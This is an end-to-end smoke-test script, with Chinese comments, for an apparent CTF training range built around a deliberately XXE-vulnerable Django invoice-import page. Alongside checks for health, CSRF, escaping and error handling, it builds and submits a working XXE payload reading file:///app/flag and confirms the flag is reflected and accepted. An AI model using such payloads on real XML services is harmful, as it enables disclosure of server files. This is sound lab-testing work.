#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 10（xxe-python-django）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查且不泄露 Flag
  2. 首页为中文“票流 · 电子发票导入”业务页，含预填示例 XML、编辑框与文件上传
  3. 首页无题面、Hint、CWE/OWASP、Flag 提交表单或“XXE/外部实体”等提示
  4. 静态样式表与站点图标可正常加载
  5. 表单 CSRF 校验生效
  6. 正常功能：示例 XML 文本提交、上传 XML 文件（文件优先）、字段展示与 HTML 转义
  7. 异常输入：畸形 XML、错误根节点、空提交、超过 256 KB 均返回友好错误而非 500
  8. Flag 不能通过 /flag、/app/flag、/static/flag 直接访问
  9. 真实 XXE：上传及在线编辑带 <!ENTITY xxe SYSTEM "file:///app/flag"> 的 XML，
     外部实体被展开到发票抬头与购方名称并在页面回显
  10. /verify 错误/缺失/空值/非字符串/畸形 JSON 返回 false，漏洞取得的 Flag 返回 true
  11. 漏洞利用后健康检查、首页与正常解析仍可用（无持久化测试残留）

用法：
  python scripts/smoke_test.py --base-url http://127.0.0.1:18010 \
      --expected-flag "flag{dev_xxe_python_django_2026}"
"""

from __future__ import annotations

import argparse
import html
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import uuid
from http.cookiejar import CookieJar
from typing import Any

SAMPLE_TITLE = "电子发票（增值税专用发票）"
SAMPLE_NUMBER = "FP-2026-0018"
SAMPLE_BUYER = "青禾设计工作室"
SAMPLE_ITEM = "云存储服务（年度）"
SAMPLE_TOTAL = "¥8,988.80"
TEXT_LIMIT = 256 * 1024


def make_client() -> urllib.request.OpenerDirector:
    """带 CookieJar 的客户端，用于保存 Django CSRF Cookie。"""

    return urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(CookieJar())
    )


def call(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 20.0,
) -> tuple[int, dict[str, str], str, str]:
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=timeout) as resp:
            return (
                resp.status,
                {k.lower(): v for k, v in resp.headers.items()},
                resp.read().decode("utf-8", errors="replace"),
                resp.geturl(),
            )
    except urllib.error.HTTPError as err:
        body = err.read().decode("utf-8", errors="replace") if err.fp else ""
        resp_headers = (
            {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        )
        return err.code, resp_headers, body, err.geturl()


def post_form(
    opener: urllib.request.OpenerDirector,
    url: str,
    fields: dict[str, str],
) -> tuple[int, dict[str, str], str, str]:
    data = urllib.parse.urlencode(fields).encode("utf-8")
    return call(
        opener,
        "POST",
        url,
        data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )


def post_multipart(
    opener: urllib.request.OpenerDirector,
    url: str,
    fields: dict[str, str],
    filename: str,
    content: bytes,
    content_type: str,
) -> tuple[int, dict[str, str], str, str]:
    boundary = "----InvoiceFlowSmoke" + uuid.uuid4().hex
    chunks: list[bytes] = []
    for name, value in fields.items():
        chunks.extend(
            [
                f"--{boundary}\r\n".encode("utf-8"),
                (
                    f'Content-Disposition: form-data; name="{name}"\r\n\r\n'
                ).encode("utf-8"),
                value.encode("utf-8"),
                b"\r\n",
            ]
        )
    safe_name = filename.replace('"', "").replace("\r", "").replace("\n", "")
    chunks.extend(
        [
            f"--{boundary}\r\n".encode("utf-8"),
            (
                f'Content-Disposition: form-data; name="invoice_file"; '
                f'filename="{safe_name}"\r\n'
            ).encode("utf-8"),
            f"Content-Type: {content_type}\r\n\r\n".encode("utf-8"),
            content,
            b"\r\n",
            f"--{boundary}--\r\n".encode("utf-8"),
        ]
    )
    return call(
        opener,
        "POST",
        url,
        data=b"".join(chunks),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
    )


def post_json(
    opener: urllib.request.OpenerDirector,
    url: str,
    payload: dict[str, Any],
) -> tuple[int, dict[str, str], str, str]:
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    return call(
        opener,
        "POST",
        url,
        data=data,
        headers={"Content-Type": "application/json; charset=utf-8"},
    )


def as_json(body: str) -> dict[str, Any]:
    try:
        value = json.loads(body)
    except (ValueError, TypeError):
        return {}
    return value if isinstance(value, dict) else {}


def extract_csrf(page: str) -> str:
    match = re.search(
        r'name="csrfmiddlewaretoken"\s+value="([^"]+)"', page, re.I
    )
    return match.group(1) if match else ""


def extract_editor_xml(page: str) -> str:
    match = re.search(
        r'<textarea\b[^>]*\bname="xml_text"[^>]*>(.*?)</textarea>',
        page,
        re.S | re.I,
    )
    return html.unescape(match.group(1)).strip() if match else ""


def field_value(page: str, field: str) -> str:
    """读取带 data-field 的结果字段（先反转义 HTML，再比较业务值）。"""

    match = re.search(
        r'<[a-z0-9]+\b[^>]*\bdata-field="'
        + re.escape(field)
        + r'"[^>]*>(.*?)</[a-z0-9]+>',
        page,
        re.S | re.I,
    )
    return html.unescape(match.group(1)).strip() if match else ""


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def build_xxe_payload(sample: str) -> str:
    payload = sample.replace(
        '<?xml version="1.0" encoding="UTF-8"?>',
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        "<!DOCTYPE invoice [\n"
        '  <!ENTITY xxe SYSTEM "file:///app/flag">\n'
        "]>",
        1,
    )
    payload = payload.replace(
        f"<title>{SAMPLE_TITLE}</title>", "<title>&xxe;</title>", 1
    )
    payload = payload.replace(
        f"<name>{SAMPLE_BUYER}</name>", "<name>&xxe;</name>", 1
    )
    return payload


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(
        description="xxe-python-django end-to-end smoke test"
    )
    parser.add_argument(
        "--base-url",
        default="http://127.0.0.1:8000",
        help="靶场实例访问地址（默认 http://127.0.0.1:8000）",
    )
    parser.add_argument(
        "--expected-flag",
        default="",
        help=(
            "期望的 Flag（调度器注入值）；不填则从 XXE 回显中提取并调用 /verify 校验"
        ),
    )
    args = parser.parse_args()

    base = args.base_url.rstrip("/")
    expected = args.expected_flag.strip()
    leak_markers = ["flag{"] + ([expected] if expected else [])
    c = Checker()
    browser = make_client()
    import_url = f"{base}/invoices/import/"

    print(
        "=== xxe-python-django smoke test | "
        f"base={base} | expected_flag={'<provided>' if expected else '<not provided>'} ==="
    )

    # ---------- 健康检查与首页 ----------
    status, _, health_body, _ = call(browser, "GET", f"{base}/healthz")
    health = as_json(health_body)
    c.check(
        "healthz returns 200 with status UP",
        status == 200
        and health.get("status") == "UP"
        and health.get("app") == "InvoiceFlow",
        f"HTTP {status} {health_body.strip()[:120]}",
    )
    c.check(
        "health endpoint does not leak the flag",
        not any(marker in health_body for marker in leak_markers),
        "no flag value in /healthz",
    )

    status, _, home, _ = call(browser, "GET", f"{base}/")
    csrf_token = extract_csrf(home)
    sample_xml = extract_editor_xml(home)
    c.check(
        "home renders the Chinese invoice import workspace",
        status == 200
        and "<title>电子发票导入 · 票流</title>" in home
        and '<form class="import-form" action="/invoices/import/" method="post" enctype="multipart/form-data">'
        in home
        and 'name="xml_text"' in home
        and 'name="invoice_file"' in home
        and "<h1>电子发票导入</h1>" in home
        and "解析并预览" in home,
        f"HTTP {status} bytes={len(home.encode('utf-8'))}",
    )
    c.check(
        "home prefills a valid normal sample XML and no XML entity payload",
        sample_xml.startswith('<?xml version="1.0" encoding="UTF-8"?>')
        and "<invoice>" in sample_xml
        and f"<title>{SAMPLE_TITLE}</title>" in sample_xml
        and "<buyer>" in sample_xml
        and "<lineItems>" in sample_xml
        and "<summary>" in sample_xml
        and sample_xml.endswith("</invoice>")
        and "<!DOCTYPE" not in sample_xml
        and "&xxe;" not in sample_xml
        and not any(marker in sample_xml for marker in leak_markers),
        f"sample chars={len(sample_xml)}",
    )
    c.check(
        "home page has a CSRF token before submitting",
        len(csrf_token) >= 20,
        f"token length={len(csrf_token)}",
    )

    stylesheet_path = "/static/billing/style.css"
    status, headers, css_body, _ = call(
        browser, "GET", f"{base}{stylesheet_path}"
    )
    c.check(
        "workspace stylesheet is served to browsers",
        status == 200
        and "text/css" in headers.get("content-type", "").lower()
        and ".topbar" in css_body
        and ".invoice-title" in css_body
        and ".result-card" in css_body,
        f"HTTP {status} content-type={headers.get('content-type', '')} bytes={len(css_body.encode('utf-8'))}",
    )
    status, headers, _, _ = call(
        browser, "GET", f"{base}/static/billing/favicon.svg"
    )
    c.check(
        "site icon is served as a static asset",
        status == 200 and "image/svg+xml" in headers.get("content-type", "").lower(),
        f"HTTP {status} content-type={headers.get('content-type', '')}",
    )

    forbidden = (
        "题目",
        "挑战",
        "靶场",
        "hint",
        "flag",
        "cwe",
        "owasp",
        "a02:2025",
        "漏洞",
        "分值",
        "verify",
        "xxe",
        "外部实体",
    )
    lowered_home = home.lower()
    c.check(
        "home contains no challenge hints, scoring or flag submission UI",
        all(token not in lowered_home for token in forbidden),
        "only business workspace content is rendered",
    )
    c.check(
        "initial home page does not leak the flag",
        not any(marker in home for marker in leak_markers),
        "no flag value in initial HTML",
    )

    # ---------- CSRF ----------
    bare_client = make_client()
    status, _, body, _ = post_form(
        bare_client, import_url, {"xml_text": sample_xml}
    )
    c.check(
        "invoice import form enforces CSRF protection",
        status == 403 and not any(marker in body for marker in leak_markers),
        f"POST without CSRF token -> HTTP {status}",
    )

    # ---------- 正常功能：示例文本解析 ----------
    status, _, sample_page, _ = post_form(
        browser,
        import_url,
        {"csrfmiddlewaretoken": csrf_token, "xml_text": sample_xml},
    )
    c.check(
        "normal sample XML submitted from the editor parses successfully",
        status == 200
        and "解析成功" in sample_page
        and "导入未完成" not in sample_page
        and "发票预览" in sample_page,
        f"HTTP {status} bytes={len(sample_page.encode('utf-8'))}",
    )
    expected_fields = (
        SAMPLE_TITLE,
        SAMPLE_NUMBER,
        "2026-12-18",
        SAMPLE_BUYER,
        "91310105MA1F4T9L2C",
        "上海市长宁区虹桥路 188 号",
        "云杉科技（上海）有限公司",
        "91310000MA1X8K2P7Q",
        SAMPLE_ITEM,
        "100GB",
        "技术支持服务",
        "标准版",
        "¥6,000.00",
        "¥2,480.00",
        "¥8,480.00",
        "¥508.80",
        SAMPLE_TOTAL,
    )
    missing_fields = [value for value in expected_fields if value not in sample_page]
    c.check(
        "parsed preview shows invoice title, parties, line items and totals",
        not missing_fields,
        "all 17 expected values present" if not missing_fields else f"missing={missing_fields}",
    )
    c.check(
        "sample result labels its source and shows no error",
        "来源：示例报文" in sample_page
        and "导入未完成" not in sample_page
        and "解析成功" in sample_page,
        "source=示例报文",
    )

    # ---------- 正常功能：Django 模板转义 ----------
    script_title = "电子发票<script>alert('invoice')</script>{{ 7*7 }}"
    xss_xml = sample_xml.replace(
        f"<title>{SAMPLE_TITLE}</title>",
        "<title>电子发票&lt;script&gt;alert('invoice')&lt;/script&gt;{{ 7*7 }}</title>",
        1,
    )
    status, _, xss_page, _ = post_form(
        browser,
        import_url,
        {"csrfmiddlewaretoken": csrf_token, "xml_text": xss_xml},
    )
    escaped_field = field_value(xss_page, "invoice-title")
    c.check(
        "a normal invoice title containing markup-like text is parsed and escaped",
        status == 200
        and escaped_field == script_title
        and "&lt;script&gt;" in xss_page
        and "<script>alert('invoice')</script>" not in xss_page,
        f"HTTP {status} DOM title={escaped_field!r}; raw script rendered=False",
    )
    c.check(
        "Django template syntax in invoice values is rendered literally (no SSTI)",
        "{{ 7*7 }}" in escaped_field and "49" not in escaped_field,
        f"DOM title={escaped_field!r}",
    )

    # ---------- 正常功能：上传文件，且文件优先于文本 ----------
    upload_xml = sample_xml.replace(SAMPLE_NUMBER, "FP-2026-0099", 1)
    upload_xml = upload_xml.replace(
        f"<name>{SAMPLE_BUYER}</name>", "<name>星河书店</name>", 1
    )
    upload_xml = upload_xml.replace(
        f"<name>{SAMPLE_ITEM}</name>", "<name>数据备份服务</name>", 1
    )
    status, _, upload_page, _ = post_multipart(
        browser,
        import_url,
        {"csrfmiddlewaretoken": csrf_token, "xml_text": sample_xml},
        "stars-invoice.xml",
        upload_xml.encode("utf-8"),
        "application/xml",
    )
    c.check(
        "normal XML file upload is accepted and parsed",
        status == 200
        and "解析成功" in upload_page
        and "导入未完成" not in upload_page
        and "来源：上传文件 · stars-invoice.xml" in upload_page,
        f"HTTP {status}",
    )
    c.check(
        "uploaded invoice fields are rendered from the uploaded file",
        all(
            value in upload_page
            for value in (
                "FP-2026-0099",
                "星河书店",
                "数据备份服务",
                "¥8,988.80",
            )
        )
        and "<title>电子发票导入 · 票流</title>" in upload_page,
        "FP-2026-0099 / 星河书店 / 数据备份服务 present",
    )
    c.check(
        "uploaded file takes precedence over textarea content",
        SAMPLE_BUYER not in upload_page,
        f"textarea sample buyer {SAMPLE_BUYER!r} absent from result",
    )

    # ---------- 异常输入 ----------
    bad_xml = "<invoice><header><title>未闭合"
    status, _, bad_page, _ = post_form(
        browser,
        import_url,
        {"csrfmiddlewaretoken": csrf_token, "xml_text": bad_xml},
    )
    traceback_tokens = (
        "Traceback",
        "XMLSyntaxError",
        "Exception Value",
        "lxml",
        "DEBUG = True",
        "request.POST",
    )
    c.check(
        "malformed XML returns a friendly 400 page without a traceback",
        status == 400
        and "导入未完成" in bad_page
        and "无法解析" in bad_page
        and "解析并预览" in bad_page
        and not any(token in bad_page for token in traceback_tokens)
        and not any(marker in bad_page for marker in leak_markers),
        f"HTTP {status}",
    )

    status, _, root_page, _ = post_form(
        browser,
        import_url,
        {
            "csrfmiddlewaretoken": csrf_token,
            "xml_text": "<order><id>1</id></order>",
        },
    )
    c.check(
        "an XML document with an unexpected root is rejected with a friendly 400",
        status == 400
        and "根节点应为" in root_page
        and not any(token in root_page for token in traceback_tokens),
        f"HTTP {status}",
    )

    status, _, empty_page, _ = post_form(
        browser,
        import_url,
        {"csrfmiddlewaretoken": csrf_token, "xml_text": "   "},
    )
    c.check(
        "an empty XML submission returns a friendly 400",
        status == 400
        and "请粘贴发票 XML 内容" in empty_page
        and not any(token in empty_page for token in traceback_tokens),
        f"HTTP {status}",
    )

    oversized_xml = "<invoice>" + (" " * (TEXT_LIMIT + 16)) + "</invoice>"
    status, _, large_page, _ = post_form(
        browser,
        import_url,
        {"csrfmiddlewaretoken": csrf_token, "xml_text": oversized_xml},
    )
    c.check(
        "oversized XML is rejected with a friendly 413 and the 256 KB limit",
        status == 413
        and "超过 256 KB 限制" in large_page
        and not any(token in large_page for token in traceback_tokens)
        and not any(marker in large_page for marker in leak_markers),
        f"HTTP {status} submitted bytes={len(oversized_xml.encode('utf-8'))}",
    )

    # ---------- Flag 暴露面 ----------
    direct_results: list[str] = []
    direct_ok = True
    for path in ("/flag", "/app/flag", "/static/flag"):
        status, _, body, _ = call(browser, "GET", f"{base}{path}")
        direct_results.append(f"{path}={status}")
        if status != 404 or any(marker in body for marker in leak_markers):
            direct_ok = False
    c.check(
        "the flag file is not served by any direct or static URL",
        direct_ok,
        ", ".join(direct_results),
    )

    # ---------- 真实 XXE：上传文件 ----------
    xxe_xml = build_xxe_payload(sample_xml)
    payload_well_formed = (
        '<!DOCTYPE invoice [' in xxe_xml
        and '<!ENTITY xxe SYSTEM "file:///app/flag">' in xxe_xml
        and "<title>&xxe;</title>" in xxe_xml
        and "<name>&xxe;</name>" in xxe_xml
    )
    c.check(
        "smoke test constructs the exact external-entity payload",
        payload_well_formed,
        'ENTITY xxe SYSTEM "file:///app/flag" referenced in title and buyer',
    )

    status, _, xxe_page, _ = post_multipart(
        browser,
        import_url,
        {"csrfmiddlewaretoken": csrf_token, "xml_text": sample_xml},
        "invoice-xxe.xml",
        xxe_xml.encode("utf-8"),
        "application/xml",
    )
    reflected_title = field_value(xxe_page, "invoice-title")
    reflected_buyer = field_value(xxe_page, "buyer-name")
    c.check(
        "XXE payload uploaded as XML parses successfully and reaches the preview",
        status == 200
        and "解析成功" in xxe_page
        and "导入未完成" not in xxe_page
        and "来源：上传文件 · invoice-xxe.xml" in xxe_page,
        f"HTTP {status}",
    )

    if expected:
        candidate = expected if reflected_title == expected and reflected_buyer == expected else ""
    else:
        regex_match = re.search(r"flag\{[^{}\s<>]+\}", reflected_title)
        if regex_match:
            candidate = regex_match.group(0)
        elif (
            reflected_title
            and reflected_title == reflected_buyer
            and reflected_title not in ("未命名发票", "未填写")
        ):
            candidate = reflected_title
        else:
            candidate = ""

    c.check(
        "external entity is expanded into the invoice title field",
        bool(candidate) and reflected_title == candidate,
        f"title={reflected_title or '(empty)'}",
    )
    c.check(
        "external entity is expanded into the buyer name field",
        bool(candidate) and reflected_buyer == candidate,
        f"buyer={reflected_buyer or '(empty)'}",
    )
    c.check(
        "the XXE result matches the runtime flag",
        bool(candidate)
        and (candidate == expected if expected else candidate.startswith("flag{")),
        f"expected={expected or '<not provided>'} extracted={candidate or '(none)'}",
    )

    # ---------- 真实 XXE：在线编辑框（浏览器路径） ----------
    status, _, inline_page, _ = post_form(
        browser,
        import_url,
        {"csrfmiddlewaretoken": csrf_token, "xml_text": xxe_xml},
    )
    c.check(
        "XXE also succeeds when the payload is pasted into the XML editor",
        status == 200
        and "解析成功" in inline_page
        and "来源：在线编辑" in inline_page
        and bool(candidate)
        and field_value(inline_page, "invoice-title") == candidate
        and field_value(inline_page, "buyer-name") == candidate,
        f"HTTP {status} inline title={field_value(inline_page, 'invoice-title') or '(empty)'}",
    )

    # ---------- /verify 负例 ----------
    for name, payload in (
        (
            "/verify rejects a wrong flag",
            {"flag": "flag{definitely_wrong_xxe_9f3c}"},
        ),
        ("/verify treats a missing flag as not passed", {"note": "x"}),
        ("/verify treats an empty flag as not passed", {"flag": ""}),
        ("/verify treats a non-string flag as not passed", {"flag": 12345}),
        ("/verify treats a null flag as not passed", {"flag": None}),
    ):
        status, _, body, _ = post_json(browser, f"{base}/verify", payload)
        c.check(
            name,
            status == 200 and as_json(body).get("passed") is False,
            f"HTTP {status} {body.strip()}",
        )

    status, _, malformed_body, _ = call(
        browser,
        "POST",
        f"{base}/verify",
        data=b'{"flag":',
        headers={"Content-Type": "application/json"},
    )
    c.check(
        "/verify treats malformed JSON as not passed",
        status == 200 and as_json(malformed_body).get("passed") is False,
        f"HTTP {status} {malformed_body.strip()}",
    )

    if candidate:
        status, _, body, _ = post_json(
            browser, f"{base}/verify", {"flag": candidate}
        )
        c.check(
            "/verify accepts the flag obtained through XXE",
            status == 200 and as_json(body).get("passed") is True,
            f"HTTP {status} {body.strip()}",
        )
    else:
        c.check(
            "/verify accepts the flag obtained through XXE",
            False,
            "no flag extracted from the XXE preview",
        )

    status, _, body, _ = call(browser, "GET", f"{base}/verify")
    c.check(
        "/verify rejects non-POST methods with 405 and passed=false",
        status == 405 and as_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )

    # ---------- 利用后功能与无残留 ----------
    status, _, health_after, _ = call(browser, "GET", f"{base}/healthz")
    c.check(
        "health endpoint remains UP after the exploit",
        status == 200 and as_json(health_after).get("status") == "UP",
        f"HTTP {status} {health_after.strip()}",
    )

    status, _, home_after, _ = call(browser, "GET", f"{base}/")
    csrf_after = extract_csrf(home_after) or csrf_token
    c.check(
        "a clean home page after the exploit still contains no flag",
        status == 200
        and "电子发票导入" in home_after
        and extract_editor_xml(home_after) == sample_xml
        and not any(marker in home_after for marker in leak_markers),
        f"HTTP {status} sample restored; flag absent",
    )

    status, _, final_page, _ = post_form(
        browser,
        import_url,
        {"csrfmiddlewaretoken": csrf_after, "xml_text": sample_xml},
    )
    c.check(
        "normal invoice parsing still works after the exploit",
        status == 200
        and "解析成功" in final_page
        and SAMPLE_TITLE in final_page
        and SAMPLE_BUYER in final_page
        and SAMPLE_TOTAL in final_page
        and "导入未完成" not in final_page
        and not any(marker in final_page for marker in leak_markers),
        f"HTTP {status}",
    )

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
